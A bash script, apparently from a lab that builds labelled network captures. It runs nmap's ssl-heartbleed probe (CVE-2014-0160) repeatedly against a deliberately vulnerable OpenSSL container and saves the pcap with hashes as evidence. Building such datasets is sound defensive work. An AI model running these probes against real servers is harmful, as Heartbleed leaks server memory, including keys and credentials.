#!/usr/bin/env bash
# Heartbleed: CVE-2014-0160 probe against victim-tls (secure.corp.lab,
# 10.10.10.30:443), a deliberately vulnerable OpenSSL 1.0.1e server.
# Repeated ssl-heartbleed probes from the attacker container (10.10.1.11),
# captured on r1's servers-facing interface like every other attack.
# The benign HTTPS baseline was removed: it landed in the attack pcap and got
# the attack label. Benign traffic belongs in benign captures.
# Isolated lab only: dedicated vulnerable container, bounded run.
# Usage: attacks/heartbleed.sh <prefix> -> captures/<prefix>_heartbleed.pcap
set -Eeuo pipefail
source "$(dirname "$0")/lib_capture.sh"

prefix="${1:?usage: attacks/heartbleed.sh <prefix>  e.g. attacks/heartbleed.sh run1}"
name="${prefix}_heartbleed"
victim_dns="secure.corp.lab"
victim_ip="10.10.10.30"
victim_port="443"
rounds=5          # probe rounds
probe_pause=4     # seconds between rounds

pick_attacker
param label HEARTBLEED
echo "===== PRE-FLIGHT ====="
$compose exec -T "$attacker" getent hosts "$victim_dns" >/dev/null || { echo "ERROR: $victim_dns does not resolve; check dns container"; exit 1; }
$compose exec -T "$attacker" nmap -n -Pn -p"$victim_port" "$victim_ip" | grep -q "open" || { echo "ERROR: $victim_ip:$victim_port not reachable"; exit 1; }
echo "  $victim_dns resolves, $victim_ip:$victim_port open"
init_capture

echo "===== ATTACK: $rounds ssl-heartbleed rounds ====="
start_capture "$name"
for i in $(seq "$rounds"); do
  echo "  round $i/$rounds"
  $compose exec -T "$attacker" nmap -n -Pn -p"$victim_port" --script ssl-heartbleed --script-timeout 60s "$victim_ip" || true
  sleep "$probe_pause"
done
stop_capture "$name"

echo "===== EVIDENCE ====="
sha256sum "captures/$name.pcap" | tee "captures/$name.sha256"
capinfos "captures/$name.pcap" 2>/dev/null | tee "captures/$name.capinfos.txt" || true

echo "done: captures/$name.pcap"
